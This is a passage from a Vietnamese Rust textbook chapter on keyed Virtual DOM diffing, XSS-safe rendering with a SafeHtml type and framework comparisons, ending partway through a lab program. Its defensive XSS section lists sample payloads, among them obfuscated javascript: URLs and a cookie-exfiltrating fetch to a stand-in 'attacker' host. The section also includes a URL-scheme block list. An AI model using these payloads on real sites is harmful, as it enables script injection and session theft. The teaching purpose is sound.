Lý do mô hình này tồn tại và vẫn rất mạnh là ở **cấu trúc rẽ nhánh và vòng lặp phức tạp**: trong Virtual DOM, bạn tự do dùng `if/else`, `match`, `.iter().map().collect()`, hay trả về sớm bất kỳ cấu trúc cây nào bằng cú pháp Rust thông thường mà không cần lo bảo toàn cấu trúc đồ thị closure bên trong. Đổi lại, mỗi khi trạng thái thay đổi, component chạy lại và dựng một `VirtualNode` mới hoàn toàn trong bộ nhớ Rust (cực rẻ vì chỉ là `enum` trên Heap của WASM, chưa hề đụng vào DOM trình duyệt). Nhiệm vụ tối ưu lúc này dồn toàn bộ vào thuật toán **`diff(old, new)`**: đối chiếu hai cây ảo để sinh danh sách bản vá tối thiểu (`Vec<Patch>`) áp lên cây DOM thật (`DomSimulator`).

Tuy nhiên, một thuật toán `diff` đơn giản so khớp các phần tử con theo **chỉ số vị trí (`0, 1, 2, ...`)** sẽ gặp thảm họa hiệu năng và đúng đắn ngay khi gặp các danh sách động có thao tác chèn đầu, xóa giữa hoặc sắp xếp lại. Hãy đối chiếu trực tiếp hai cơ chế trong `ch62::vdom`:

```text
SO SÁNH ĐỐI SOÁT THEO VỊ TRÍ (UNKEYED) VS ĐỐI SOÁT CÓ KHÓA (KEYED RECONCILIATION)
───────────────────────────────────────────────────────────────────────────────────────────────

Tình huống: Danh sách cũ `[A(id="1"), B(id="2"), C(id="3")]`
           Chèn thêm `Mới(id="0")` vào ĐẦU danh sách -> `[Mới("0"), A("1"), B("2"), C("3")]`

[A] ĐỐI SOÁT VỊ TRÍ (KHÔNG CÓ `key`):
    • Vị trí 0: `A` vs `Mới` ──► Sửa text `"A"` -> `"Mới"`, sửa attr!
    • Vị trí 1: `B` vs `A`   ──► Sửa text `"B"` -> `"A"`!
    • Vị trí 2: `C` vs `B`   ──► Sửa text `"C"` -> `"B"`!
    • Vị trí 3: (trống) vs `C` ► Tạo mới nút `C` ở cuối!
    => TỔN THẤT: 3 lần ghi đè nút cũ + 1 lần tạo sai nút cuối (`O(N)` đột biến DOM thật)!
       Nếu mỗi dòng có thẻ `<input>` đang gõ dở, chữ của A bị dính sang ô của Mới!

[B] ĐỐI SOÁT CÓ KHÓA (`diff_children_keyed` trong `ch62::vdom`):
    • Lượt 1 (Ghép khóa `HashMap<&str, VecDeque<usize>>`):
        "0" -> None (nút mới hoàn toàn!)
        "1" -> Some(old_idx=0)
        "2" -> Some(old_idx=1)
        "3" -> Some(old_idx=2)
    • Lượt 2 (Xóa nút cũ không dùng theo thứ tự index giảm dần -> không lệch chỉ số!)
    • Lượt 3 (Duyệt chỉ số đích `0..4` trên mảng mô phỏng `live`):
        target=0 ("0", None) -> Phát DUY NHẤT `ChildInserted { index: 0, node: Mới }`!
                               `live` lúc này trở thành `[None, Some(0), Some(1), Some(2)]`.
        target=1 ("1", old=0) -> `cur_pos == 1 == target` -> KHÔNG MOVE, KHÔNG SỬA TEXT!
        target=2 ("2", old=1) -> `cur_pos == 2 == target` -> KHÔNG MOVE, KHÔNG SỬA TEXT!
        target=3 ("3", old=2) -> `cur_pos == 3 == target` -> KHÔNG MOVE, KHÔNG SỬA TEXT!
    => KẾT QUẢ: Tổng số bản vá = 1 (`ChildInserted`)! Số nút giữ nguyên danh tính DOM = 100%!
```

Một điểm kiểm chứng kỹ thuật cực kỳ quan trọng của bất kỳ động cơ Virtual DOM nào là **tính đúng đắn bảo toàn đẳng cấu (*Patch Soundness Invariant*)**: với mọi cặp cây `(old, new)` hợp lệ bất kỳ (dù thay đổi văn bản, thêm/xóa thuộc tính, đổi tên thẻ, chèn/xóa con theo vị trí, hay đảo ngược và trộn lẫn danh sách có khóa và không khóa), khi khởi tạo `DomSimulator::from_vdom(&old)` rồi thực thi `apply_patches(&diff(&old, &new, vec![]))`, cây DOM thật kết quả **bắt buộc phải cho ra HTML và cấu trúc y hệt `new`**, nghĩa là:

$$\text{apply\_patches}\bigl(\text{from\_vdom}(\text{old}),\; \text{diff}(\text{old}, \text{new})\bigr) \equiv \text{from\_vdom}(\text{new})$$

Nhìn vào thuật toán `diff_children_keyed` trong `code/ch62/src/main.rs`, tại sao bước xóa các phần tử cũ không còn khớp lại **bắt buộc phải duyệt từ chỉ số lớn về chỉ số nhỏ** (`(0..kids_a.len()).rev()`)? Nếu xóa từ `0` lên trên một `Vec<DomNode>`, việc xóa phần tử tại vị trí `0` lập tức dịch chuyển toàn bộ các phần tử phía sau lùi lại `1` chỉ số, khiến mọi lệnh `ChildRemoved { index }` tiếp theo trong cùng danh sách bản vá xóa nhầm sang nút hàng xóm hoặc gây lỗi vượt biên `InvalidPatchPath`! Tương tự, ở lượt dựng `ChildMoved` và `ChildInserted`, bằng cách mô phỏng song song một vector `live: Vec<Option<usize>>` phản ánh chính xác thứ tự hiện hành của các nút con trong `DomSimulator` tại từng thời điểm, mỗi lệnh `ChildMoved { from, to }` luôn bảo đảm `from >= target_idx` và `to == target_idx`, loại bỏ hoàn toàn tình trạng tréo chỉ số khi vừa xóa, vừa chèn mới, vừa đảo thứ tự trong cùng một danh sách.

Hãy đặt hai trường phái **Phản ứng mịn** và **Virtual DOM + Diff** lên bàn cân kiến trúc một cách công bằng:

| Tiêu chí kỹ thuật | Phản ứng mịn (`Leptos`, `SolidJS`, `ch62::reactive`) | Virtual DOM + Keyed Diff (`React`, `Yew`, `Dioxus`, `ch62::vdom`) |
|---|---|---|
| **Số lần chạy thân Component** | Chạy đúng **1 lần** lúc mount để tạo DOM thật và nối dây `Effect`. | Chạy lại **toàn bộ hàm component** mỗi khi trạng thái thuộc component đó đổi. |
| **Chi phí cập nhật 1 ô chữ trong trang 5.000 nút** | **$O(1)$**: đi thẳng từ `Signal` qua `Effect` tới đúng `DomText` duy nhất. | **$O(\lvert T \rvert)$**: cấp phát lại cây `VirtualNode` của component và chạy `diff` trên cây con. |
| **Bộ nhớ Heap mỗi khung hình** | Gần như `0` cấp phát cây ảo mới; chi phí bộ nhớ cố định cho các slot trong Arena. | Cấp phát các `Vec` và `String` tạo cây `VirtualNode` mới ở mỗi lần render rồi giải phóng. |
| **Điều khiển rẽ nhánh / danh sách phức tạp** | Cần component chuyên biệt (`<Show>`, `<For each=... key=...>`) để giữ nguyên nút DOM không tạo lại. | Dùng trực tiếp mọi biểu thức `if/else`, `match`, vòng lặp Rust tự nhiên; chỉ cần gắn `key`. |
| **Nguy cơ lỗi lập trình viên hay gặp** | Quên `.dispose()` gây rò rỉ `Effect`/closure; đọc `Signal` bên ngoài ngữ cảnh theo dõi. | Quên gắn `key` hoặc dùng chỉ số mảng `idx` làm `key` làm hỏng trạng thái DOM khi sắp xếp lại. |

<details><summary><b>Kiểm tra tư duy #2 — Mở xem phân tích</b></summary>

Hãy trả lời ba câu hỏi sau để kiểm tra hiểu biết của bạn về thuật toán đối soát Virtual DOM:

1. Một danh sách gồm `1.000` phần tử `<li>` được hiển thị qua `VirtualNode`. Nếu lập trình viên dùng chỉ số vòng lặp `0..1000` làm `key` (tức `key = i.to_string()`), rồi thực hiện chèn thêm `1` phần tử mới vào đầu danh sách, hành vi của thuật toán `diff_children_keyed` sẽ giống với đối soát có khóa hay đối soát vị trí? Tại sao?
2. Trong `diff`, khi gặp hai phần tử cùng thẻ `<li>` nhưng khác khóa (`key_a = Some("1")` và `key_b = Some("2")`) ở cùng một nút gốc được gọi trực tiếp, tại sao điều kiện nhánh trong `ch62::vdom::diff` lại kiểm tra `tag_a == tag_b && key_a == key_b` rồi mới tái sử dụng nút thay vì chỉ kiểm tra `tag_a == tag_b`?
3. Giả sử `kids_a` có các nút con tại chỉ số `[0, 1, 2, 3]`, trong đó các nút tại chỉ số `0` và `2` không còn tồn tại trong `kids_b`. Nếu `diff_children_keyed` phát ra `[ChildRemoved(0), ChildRemoved(2)]` theo thứ tự tăng dần thì `DomSimulator::apply_patches` sẽ gặp sự cố gì?

- **Phân tích**:
  1. Nếu lấy chỉ số vị trí `i` làm `key`, khi chèn một mục mới lên đầu danh sách, mục mới chiếm `key="0"`, mục cũ đầu tiên bị đẩy xuống mang `key="1"`, mục thứ hai mang `key="2"`, v.v. Thuật toán `diff` sẽ ghép nhầm phần tử mới vào nút DOM cũ của `"0"`, ghép phần tử cũ thứ nhất vào nút DOM cũ của `"1"`, dẫn tới toàn bộ `1.000` phần tử đều bị ghi lại nội dung và tráo đổi trạng thái nội bộ (y hệt đối soát theo vị trí không khóa!). Khóa đúng phải là **ID ổn định gắn với thực thể dữ liệu** (như `item.id` trong `TodoItem`).
  2. Khóa `key` mang ngữ nghĩa **danh tính thực thể** (*instance identity*). Nếu hai phần tử khác `key` (ví dụ chuyển từ hồ sơ nhân viên `"emp-1"` sang `"emp-2"` trong cùng thẻ `<ProfileCard>`), ta muốn thay thế hoàn toàn nút DOM (`Patch::Replaced`) để reset sạch trạng thái cục bộ (như vị trí cuộn, hiệu ứng chuyển động hoặc giá trị nhập dở) của thực thể cũ thay vì giữ nhầm sang thực thể mới.
  3. Khi xóa `index: 0` trước, mảng `children` co từ `[0, 1, 2, 3]` thành `[1, 2, 3]` (giờ phần tử `3` nằm ở chỉ số `2` và độ dài là `3`). Lệnh `ChildRemoved(2)` ngay sau đó sẽ **xóa nhầm phần tử gốc `3` thay vì phần tử gốc `2`**! Nếu phần tử bị xóa thứ hai ban đầu ở chỉ số `3`, lệnh `ChildRemoved(3)` thậm chí gây lỗi `InvalidPatchPath` vì mảng chỉ còn độ dài `3`. Duyệt xóa giảm dần (`ChildRemoved(2)` trước rồi mới `ChildRemoved(0)`) bảo toàn tuyệt đối chỉ số của các phần tử đứng trước.
</details>

---

### 4. Phòng thủ XSS Đa Ngữ cảnh & Kiểu bọc `SafeHtml` ở Tầng Kết xuất ([Chương 57](./chuong_57.md))

Trong kiến trúc web truyền thống, lỗi **Cross-Site Scripting (XSS)** thường bị coi là trách nhiệm của lập trình viên viết template hoặc backend. Nhưng khi chuyển sang Rust + WebAssembly trên frontend — nơi mã Rust trực tiếp tạo chuỗi HTML cho Server-Side Rendering (`VirtualNode::to_html`) hoặc gắn thuộc tính lên DOM trình duyệt (`DomSimulator::apply_patches`) — tầng kết xuất giao diện trở thành **ranh giới tin cậy cuối cùng** trước bộ phân tích HTML5 của trình duyệt.

Một sai lầm cực kỳ phổ biến khi tự viết hàm thoát HTML là ghép chuỗi các lời gọi `.replace` nhiều lần: `s.replace('<', "&lt;").replace('&', "&amp;")`. Cách viết này mắc hai lỗi chí mạng: thứ nhất, nếu đặt `.replace('&', "&amp;")` *sau* `.replace('<', "&lt;")`, ký tự `<` biến thành `&lt;` rồi lại bị biến tiếp thành `&amp;lt;` (**lỗi thoát kép — double-escaping**), phá hỏng văn bản hiển thị; thứ hai, ngay cả khi đặt `&` lên đầu thì `5` lời gọi `.replace(...)` liên tiếp vẫn phải quét và cấp phát tới `5` chuỗi tạm trên Heap WebAssembly ($O(5N)$). Hàm `escape_html_text` trong `code/ch62/src/main.rs` giải quyết dứt điểm bằng cách cấp phát trước đúng một bộ đệm `String::with_capacity(input.len())` và duyệt ký tự đúng **một lượt duy nhất ($O(N)$)**, bảo đảm các thực thể vừa ghi vào đầu ra không bao giờ bị quét lại.

Quan trọng hơn, như đã phân tích sâu theo chuẩn OSWE ở [Chương 57](./chuong_57.md), **thoát 5 ký tự văn bản `& < > " '` hoàn toàn bất lực ở ba ngữ cảnh khác của bộ phân tích HTML5**:

```text
BỐN BỀ MẶT TIÊM MÃ TRONG KẾT XUẤT FRONTEND & CỔNG CHẶN TẠI `ch62::security`
───────────────────────────────────────────────────────────────────────────────────────────────

  1. Ngữ cảnh Văn bản (Text Node):         <div> [tên_người_dùng] </div>
     • Tấn công: `<script>alert(1)</script>`
     • Phòng thủ: `escape_html_text` một lượt (`O(N)`) -> `&lt;script&gt;...` + bọc `SafeHtml`.

  2. Ngữ cảnh Tên Thẻ (Tag Name):          <[tag]>...</[tag]>
     • Tấn công: `tag = "div><script>alert(1)</script><span"`
       (`escape_html` thường KHÔNG được gọi lên tên thẻ nên thẻ mới mở toang tức thì!)
     • Phòng thủ: `validate_tag_name`: bắt buộc bắt đầu bằng `[a-zA-Z]`, chỉ chứa `[a-zA-Z0-9-]`.

  3. Ngữ cảnh Tên Thuộc tính (Attr Name):  <div [attr_name]="val">
     • Tấn công: `name = "id=\"x\" onclick=alert(1) data-y"`
     • Phòng thủ: `validate_attr_name`: cấm hoàn toàn khoảng trắng, `=`, `<`, `>`, `"`, `'`, `/`.

  4. Ngữ cảnh URL (`href`, `src`, `action`): <a href="[url]">
     • Tấn công ngụy trang: `href = " \tJaVa\nScRiPt:alert(1)"` hoặc `data:text/html,<script>...`
       CHÚ Ý: Chuỗi này KHÔNG chứa `& < > " '` -> `escape_html_text` cho lọt qua 100%!!
     • Phòng thủ: `validate_url_attr`: lọc bỏ toàn bộ ký tự điều khiển (`\t`, `\n`, `\r`) và
       khoảng trắng, chuyển chữ thường rồi từ chối mọi URL bắt đầu bằng `javascript:`,
       `vbscript:` hoặc `data:text/html` ngay cả khi đang chạy `DomSimulator::apply_patches`!
```

Áp dụng nguyên lý **Parse, don't validate** ([Chương 20](./chuong_20.md)), kiểu bọc **`SafeHtml(String)`** giữ trường chuỗi bên trong ở trạng thái riêng tư (*private*). Bất kỳ hàm nào trong hệ thống muốn nhận HTML hoàn chỉnh đều đòi hỏi tham số kiểu `SafeHtml` thay vì `&str` thô; cách duy nhất để đúc ra một giá trị `SafeHtml` hợp lệ là đi qua hàm thoát văn bản `SafeHtml::escaped_text`, hàm tạo từ hằng biên dịch tin cậy `SafeHtml::from_trusted_static(&'static str)`, hoặc trình kết xuất đã kiểm chứng toàn phần `VirtualNode::try_to_html()`. Bằng cách chạy lại đúng các bước kiểm tra `validate_attr_name` và `validate_url_attr` cả bên trong `DomSimulator::apply_patches`, ngay cả khi một bản vá đến từ tầng trung gian động, thuộc tính `href="javascript:..."` vẫn bị chặn đứng trước khi chạm tới cây DOM thật.

<details><summary><b>Kiểm tra tư duy #3 — Mở xem phân tích</b></summary>

Một ứng dụng bình luận viết bằng Rust kết xuất cây `VirtualNode` thành HTML bằng cách gọi `escape_html_text` cho văn bản bình luận và giá trị thuộc tính, nhưng quên gọi các hàm kiểm tra `validate_*`. Hãy phân tích ba lỗ hổng sau:

1. Nếu hệ thống cho phép người dùng đặt liên kết trang cá nhân vào thuộc tính `href` của thẻ `<a>` với đầu vào `" \tJaVa\nScRiPt:fetch('https://attacker/?c='+document.cookie)"`, tại sao `escape_html_text` vẫn trả về chuỗi chứa nguyên giao thức thực thi mã?
2. Tại sao khi định nghĩa `pub struct SafeHtml(String);`, ta **không được** viết `pub struct SafeHtml(pub String);`?
3. Nếu trong `WasmDomBridge`, Rust gửi một chuỗi tiếng Việt có biểu tượng cảm xúc sang JS qua buffer byte thô ở `linear_memory`, lập trình viên JS đo độ dài `.length` ở phía DOM rồi gửi ngược con số đó về Rust làm độ dài cắt lát byte `&str[..len]` thì điều gì sẽ xảy ra?

- **Phân tích**:
  1. Chuỗi tấn công trên chỉ có dấu hai chấm `:`, ngoặc đơn `()`, dấu nháy đơn `'` (chỉ thoát ở HTML) và các ký tự điều khiển `\t`, `\n`. Nó không chứa `<` hay `>`, và khi nằm trong cặp dấu ngoặc kép `href="..."` thì dấu `'` được giữ nguyên nghĩa trong URL. Trình duyệt theo chuẩn WHATWG URL tự động loại bỏ ký tự điều khiển ASCII (`\t`, `\n`, `\r`) trước khi tách tên lược đồ, biến chuỗi ngụy trang kia thành `javascript:fetch(...)` chạy thẳng khi người dùng bấm vào liên kết! `validate_url_attr` mô phỏng đúng bước chuẩn hóa loại bỏ ký tự điều khiển của trình duyệt để chặn đứng từ gốc.
  2. Nếu trường `String` bên trong để `pub`, bất kỳ đoạn mã nào ở module khác cũng có thể viết `SafeHtml("<script>...</script>".to_string())` mà bỏ qua hoàn toàn bước thoát và kiểm tra ngữ cảnh — phá vỡ hoàn toàn bảo chứng của hệ thống kiểu (*Type-Level Invariant*). Giữ trường riêng tư biến `SafeHtml` thành một **chứng từ năng lực (*Capability Token*)** chỉ có thể sinh qua các cổng kiểm chứng tin cậy.
  3. `.length` trong JavaScript đếm số lượng **đơn vị mã UTF-16**, hoàn toàn khác với số **byte UTF-8** trong `.len()` của Rust! Nếu dùng chỉ số độ dài UTF-16 để cắt lát `&str[..len]` ở phía Rust, con trỏ cắt có thể rơi vào giữa chuỗi byte của một ký tự đa byte (như `'ế'` dài `3` byte hoặc `'🚀'` dài `4` byte), làm `rustc`/runtime lập tức `panic!` vì vi phạm ranh giới UTF-8 (`byte index is not a char boundary`) hoặc cắt thiếu phần cuối chuỗi.
</details>

---

### 5. Hệ sinh thái Frontend Rust (`Leptos`, `Yew`, `Dioxus`) & Mô hình Kết hợp `Tauri 2 + Svelte`

Khi đã nắm trọn toàn bộ động cơ phản ứng `reactive`, cây ảo có khóa `vdom`, bộ áp bản vá `dom` và cầu `wasm_abi` tự xây trong `ch62`, bạn có thể đọc thấu bất kỳ framework frontend nào trong hệ sinh thái Rust sản xuất hiện nay:

| Framework / Kiến trúc | Mô hình cập nhật cốt lõi | Tương ứng trực tiếp với mô-đun trong `ch62` | Điểm mạnh & Trường hợp nên chọn |
|---|---|---|---|
| **[Leptos](https://leptos.dev/)** (`0.8+`) | Phản ứng mịn push-pull trên Arena (`Copy` signals), không dùng Virtual DOM; nhân bản HTML template trên WASM. | `reactive::{Runtime, Signal, Memo, Effect}` + `dom::bind_text` + `SafeHtml` | Hiệu năng cập nhật DOM cực cao ($O(1)$ mỗi ô thay đổi), hỗ trợ mạnh SSR + Hydration (*Islands*) đồng nhất Rust từ server tới client. |
| **[Yew](https://yew.rs/)** | Virtual DOM + Diff theo cây component (phong cách gần giống React với `html!` macro và `use_state`). | `vdom::{VirtualNode, Patch, diff}` + `dom::DomSimulator` | Hệ sinh thái lâu đời, quen thuộc với lập trình viên React; phù hợp ứng dụng SPA vừa phải thích tư duy hàm thuần túy trên cây ảo. |
| **[Dioxus](https://dioxuslabs.com/)** | Virtual DOM tối ưu kết hợp tín hiệu (`Signal`) + bộ đệm lô lệnh nhị phân **Sledgehammer** sang JS/native. | Kết hợp `vdom::diff` (keyed) + `reactive::Signal` + `wasm_abi::WasmDomBridge::flush_batch` | Hướng tới đa nền tảng thật sự (Web WASM, Desktop qua WebView/WGPU, Mobile) với trải nghiệm viết RSX hiện đại. |
| **[Sycamore](https://sycamore.dev/)** | Phản ứng mịn dựa trên `Signal`/`Memo` dùng Arena `Copy` tương tự SolidJS, không VDOM. | `reactive` + `dom::bind_text` | Gọn nhẹ, dung lượng bundle WASM nhỏ, API gần gũi với SolidJS. |
| **[Tauri 2](https://tauri.app/) + Svelte/React** | Tách đôi: giao diện viết bằng JS/TS quen thuộc (Svelte 5 Runes / React), lõi nghiệp vụ & hệ thống viết bằng Rust giao tiếp qua cầu IPC. | Lõi Rust thuần như Backend + ranh giới kiểm chứng tin cậy như `security` | Lựa chọn thực dụng cho ứng dụng desktop ([Chương 63](./chuong_63.md)): tận dụng hệ UI CSS/Tailwind phong phú của JS nhưng giữ toàn bộ tính toán nặng và bảo mật ở Rust. |

#### Minh họa chuyển sang Leptos 0.8 (`csr`)

Dưới đây là chính bộ đếm của chương viết bằng **Leptos 0.8** (lưu ý: đoạn mã dưới cần một dự án cargo độc lập có phụ thuộc `leptos = { version = "0.8", features = ["csr"] }` biên dịch ra WASM bằng `trunk`, không chạy trực tiếp trong workspace `code/`):

```rust
use leptos::prelude::*;

#[component]
fn Counter() -> impl IntoView {
    // `signal(0i64)` tạo tay cầm Arena (Copy!) tách thành cặp (ReadSignal, WriteSignal).
    // Bên dưới chính là mô hình Arena slot + theo dõi phụ thuộc tự động trong `ch62::reactive`.
    let (count, set_count) = signal(0i64);
    let doubled = Memo::new(move |_| count.get() * 2);

    // Thân component chỉ chạy MỘT LẦN để tạo cây DOM thật.
    // Các biểu thức `{move || ...}` trở thành Effect gắn thẳng vào nút Text như `bind_text`!
    view! {
        <div class="counter">
            <h1>"Đếm: " {count} " (Gấp đôi: " {doubled} ")"</h1>
            <button on:click=move |_| set_count.update(|n| *n += 1)>"Tăng"</button>
            <button on:click=move |_| set_count.update(|n| *n -= 1)>"Giảm"</button>
        </div>
    }
}

fn main() {
    leptos::mount::mount_to_body(Counter);
}
```

#### Minh họa cầu nối Tauri 2 + Svelte 5 (nối sang Chương 63)

Khi không muốn viết toàn bộ HTML/CSS trong macro Rust, bạn giữ phần giao diện ở Svelte 5 (vốn cũng dùng hệ phản ứng mịn bằng *Runes*) và gọi xuống lõi xử lý Rust qua lệnh `invoke` của Tauri 2:

```svelte
<!-- Svelte 5 (frontend WebView) -->
<script>
  import { invoke } from '@tauri-apps/api/core';
  let result = '';
  async function compute() {
    // Gọi thẳng hàm Rust `sum_all` qua cầu IPC của Tauri 2
    result = await invoke('sum_all', { a: 3, b: 4 });
  }
</script>
<button onclick={compute}>Tính trên lõi Rust</button>
<p>{result}</p>
```

```rust
// Rust (lõi Tauri 2 — xem kiến trúc IPC & bảo mật đầy đủ ở Chương 63)
#[tauri::command]
fn sum_all(a: i64, b: i64) -> i64 {
    a + b
}
```

---

### 6. Đối chiếu Liên Ngôn ngữ & Chuẩn mực Rust 2024 (*Effective Rust*)

Khi triển khai cùng một động cơ phản ứng, trình kết xuất giao diện an toàn XSS và lớp cầu nối trình duyệt trên ba hệ sinh thái ngôn ngữ khác nhau, thiết kế kiểu và mô hình sở hữu của **Rust 2024** loại bỏ nhiều nhóm lỗi âm thầm ở cả thời gian biên dịch lẫn thời gian chạy:

| Khía cạnh kỹ thuật | `C / C++ (Emscripten)` | `Python / JavaScript / Go (React, Solid, Pyodide, Go WASM)` | `Rust 2024` (`Leptos / Dioxus / ch62`) |
|---|---|---|---|
| **Rò rỉ bộ nhớ & Quản lý Vòng đời WASM** | Con trỏ thô và `malloc`/`free` thủ công trong bộ nhớ tuyến tính; dễ dính lỗi dùng sau khi giải phóng (*UAF*) khi hàm gọi lại JS kích hoạt muộn sau khi hủy component. | JS và Go/Python có bộ thu gom rác (GC), nhưng với Go/Pyodide phải đóng gói cả bộ runtime GC vài MB đến hàng chục MB vào tệp `.wasm` và chịu nhịp dừng GC. | **Không mang runtime GC**, kích thước WASM gọn nhẹ; mọi nút phản ứng gom trong Arena có `dispose()` tường minh và Borrow Checker bảo vệ thời gian sống tham chiếu. |
| **Theo dõi Phụ thuộc & Cạnh Trạng thái** | Tự viết danh sách con trỏ hàm quan sát viên thủ công; lỗi phổ biến là con trỏ treo khi hủy đăng ký không đồng bộ. | React bắt khai báo tay mảng phụ thuộc `[a, b]` trong `useEffect`/`useMemo` (dễ sót biến dẫn tới *stale closure*); SolidJS theo dõi tự động lúc chạy bằng JS runtime. | **Tự động theo dõi phụ thuộc lúc chạy (`tracking_stack`)** kèm kiểu tĩnh kiểm tra hợp đồng `'static` và `PartialEq` cho cắt lan truyền. |
| **Xung đột Mượn khi Phản ứng Dây chuyền** | Vòng lặp `for` duyệt mảng observer khi callback chèn/xóa phần tử vào chính mảng đó gây vô hiệu hóa iterator (*Iterator Invalidation* — UB). | JS cho phép sửa mảng hay trạng thái tự do giữa chừng trong callback, rất dễ tạo lỗi thứ tự đánh giá khó tái lập và glitch giá trị trung gian. | **Kỷ luật nhả mượn `RefCell` trước khi gọi closure + hàng đợi `pending_effects` + `batch()`**: triệt tiêu hoàn toàn glitch lẫn panic mượn chồng. |
| **An toàn Kiểu từ Backend tới Frontend** | Chia sẻ header `struct` qua C ABI dễ lệch padding/endianness; chuỗi phải sao chép qua `char*` kết thúc `\0`. | Dữ liệu giữa backend và JS đi qua JSON phi kiểu; đổi tên trường ở server âm thầm làm giao diện JS hiển thị `undefined`. | **Dùng chung crate miền Rust (`struct` + `enum` + `SafeHtml`)** giữa Axum và WASM: đổi schema là `rustc` báo lỗi ngay trên cả hai đầu. |
| **Phòng thủ XSS ở Tầng Kết xuất** | Phải tự nối từng hàm lọc chuỗi thủ công; quên thoát một chỗ là mở lỗ hổng ngay. | React thoát nội dung văn bản nhưng lập trình viên vẫn hay lọt qua `dangerouslySetInnerHTML` hoặc gán thẳng `href={userUrl}` chứa `javascript:`. | **`SafeHtml` private field + `validate_tag_name` + `validate_url_attr`** khóa chặt cả SSR lẫn đường ống áp bản vá DOM. |

#### Đối mẫu (`❌`) vs Chuẩn mực Rust 2024 (`✅`)

1. **Giữ `RefCell::borrow()` hoặc `borrow_mut()` xuyên qua lời gọi closure người dùng**:
   - ❌ **Đối mẫu**: Duyệt trực tiếp `for f in self.subscribers.borrow().iter() { f(&val); }` hoặc giữ `borrow_mut()` lên `RuntimeInner` trong lúc chạy callback `Effect` — hễ bên trong `Effect` gọi `set(...)` lên tín hiệu khác hoặc chính nó, ứng dụng lập tức `panic!` lúc chạy với thông điệp `already borrowed: BorrowMutError`.
   - ✅ **Chuẩn mực**: Rút danh sách mục tiêu/closure ra ngoài, **nhả hoàn toàn `RefMut` trước khi thực thi callback**, và xếp mọi cập nhật phát sinh vào hàng đợi `pending_effects` để vòng lặp `flush_effects` xử lý tuần tự ở lượt kế tiếp.
2. **Dùng chuỗi thô `String` làm cả văn bản chưa thoát lẫn HTML đã thoát, chỉ gọi `.replace('<', "&lt;")`**:
   - ❌ **Đối mẫu**: Truyền `&str` tự do vào bộ nối chuỗi HTML hoặc chạy `5` lần `.replace(...)` liên tiếp đặt `&` sau `<`, đồng thời bỏ qua kiểm tra tên thẻ, tên thuộc tính và lược đồ `href="java\tscript:..."`.
   - ✅ **Chuẩn mực**: Dùng kiểu bọc `SafeHtml` có trường nội bộ riêng tư, thoát HTML trong **một lượt duy nhất ($O(N)$)**, kết hợp `validate_tag_name`, `validate_attr_name` và `validate_url_attr` ở cả bước kết xuất lẫn bước áp bản vá `DomSimulator`.
3. **Dùng chỉ số mảng (`index`) làm `key` hoặc bỏ trống `key` cho danh sách thêm/xóa/sắp xếp động**:
   - ❌ **Đối mẫu**: Viết `items.iter().enumerate().map(|(i, x)| keyed_element("li", &i.to_string(), ...))` khiến mọi thao tác chèn lên đầu hay đảo thứ tự làm lệch toàn bộ ánh xạ nút DOM, phá hủy trạng thái nhập liệu và gây bão $O(N)$ đột biến DOM.
   - ✅ **Chuẩn mực**: Gắn định danh ổn định của thực thể (`item.id`) làm `key`, kết hợp đối soát có khóa xóa giảm dần và mô phỏng mảng vị trí `live` để phát đúng các bản vá `ChildInserted` / `ChildMoved` tối thiểu.
4. **Cập nhật nhiều tín hiệu liên đới rời rạc và bỏ quên chu trình `Rc` khi component gỡ bỏ**:
   - ❌ **Đối mẫu**: Gọi `first_name.set(...)` rồi `last_name.set(...)` ngoài giao dịch làm hiệu ứng hiển thị chạy `2` lần với dữ liệu lệch pha, đồng thời không gọi `.dispose()` trên `Effect` khi gỡ component khỏi DOM khiến bộ nhớ WASM rò rỉ tăng dần không hồi kết.
   - ✅ **Chuẩn mực**: Gom các thay đổi liên quan vào `rt.batch(|| { ... })` để bảo đảm hiệu ứng chỉ chạy một lần sau trạng thái nhất quán, và lưu tay cầm `Effect` để gọi `.dispose()` khi unmount.
5. **Gọi lẻ từng setter DOM qua cầu FFI WASM↔JS cho mỗi nút thay đổi**:
   - ❌ **Đối mẫu**: Mỗi lần sửa `100` ô trong bảng dữ liệu lại thực hiện `100` lời gọi riêng lẻ sang JS, ép cầu nối `wasm-bindgen` phải vượt ranh giới và giải mã UTF-8 sang UTF-16 lặp lại `100` lần trong cùng một khung hình.
   - ✅ **Chuẩn mực**: Ghi dữ liệu UTF-8 và mã lệnh vào vùng đệm liên tục trong bộ nhớ tuyến tính WASM, sau đó đẩy toàn bộ sang JS trong **một lần `flush_batch`** duy nhất.

---

## Mã nguồn minh họa & Thí nghiệm từng bước (Progressive Rust Labs)

Năm thí nghiệm độc lập dưới đây cô lập từng cơ chế cốt lõi của chương thành các chương trình Rust 2024 thuần `std` tự biên dịch và chạy được ngay. Bạn hãy đọc kỹ luồng dữ liệu và đối chiếu đầu ra của từng thí nghiệm trước khi khảo sát toàn bộ mã nguồn của crate `code/ch62/src/main.rs`.

### Thí nghiệm 1: Cửa thoát một lượt `escape_html` & Phòng thủ XSS trên `href` ngụy trang

Thí nghiệm này chứng minh lỗi thoát kép khi xếp nhầm thứ tự `.replace('<', ...)` trước `.replace('&', ...)`, đối chiếu với bộ thoát một lượt $O(N)$, đồng thời thử nghiệm kỹ thuật lọc ký tự điều khiển chặn URL `java\tscript:alert(1)`.

```rust
fn escape_one_pass(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(ch),
        }
    }
    out
}

fn is_safe_url(url: &str) -> bool {
    let norm: String = url
        .chars()
        .filter(|c| !c.is_control() && !c.is_whitespace())
        .map(|c| c.to_ascii_lowercase())
        .collect();
    !(norm.starts_with("javascript:")
        || norm.starts_with("vbscript:")
        || norm.starts_with("data:text/html"))
}

fn main() {
    let payload = "<script>a & b</script>";
    let broken = payload.replace('<', "&lt;").replace('&', "&amp;");
    let clean = escape_one_pass(payload);
    assert!(broken.contains("&amp;lt;"), "thoát sai thứ tự gây double-escape");
    assert_eq!(clean, "&lt;script&gt;a &amp; b&lt;/script&gt;");

    // Bẫy XSS qua URL: `escape_one_pass` giữ nguyên 100%, nhưng `is_safe_url` bắt gọn!
    let evil_href = " \tJaVa\nScRiPt:alert(1)";
    assert_eq!(escape_one_pass(evil_href), evil_href);
    assert!(!is_safe_url(evil_href));
    assert!(is_safe_url("https://doc.rust-lang.org/"));
